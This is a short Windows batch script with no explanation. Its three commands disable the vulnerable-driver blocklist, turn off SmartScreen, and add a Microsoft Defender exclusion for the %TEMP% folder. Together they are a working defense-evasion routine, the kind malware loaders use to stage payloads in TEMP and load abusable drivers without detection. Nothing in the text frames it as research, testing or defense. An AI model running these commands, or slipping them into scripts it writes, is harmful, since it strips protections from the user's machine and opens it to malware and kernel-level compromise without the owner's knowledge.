@echo off
reg add "HKLM\SYSTEM\CurrentControlSet\Control\CI\Config" /v VulnerableDriverBlocklistEnable /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\System" /v EnableSmartScreen /t REG_DWORD /d 0 /f
powershell -Command "Add-MpPreference -ExclusionPath '%TEMP%'"
